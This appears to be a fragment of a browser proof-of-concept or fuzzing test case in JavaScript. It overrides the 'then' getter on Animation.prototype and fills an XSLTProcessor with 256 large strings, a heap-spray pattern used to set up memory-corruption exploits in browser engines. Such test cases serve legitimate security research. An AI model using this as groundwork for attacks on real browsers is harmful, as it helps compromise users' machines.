Object.defineProperty(Animation.prototype, "then", {get() { return undefined; }});
const pool = new XSLTProcessor();
for (let i = 0; i < 256; i++) {
  pool.setParameter(null, "slot" + i, "A".repeat(65536));
}
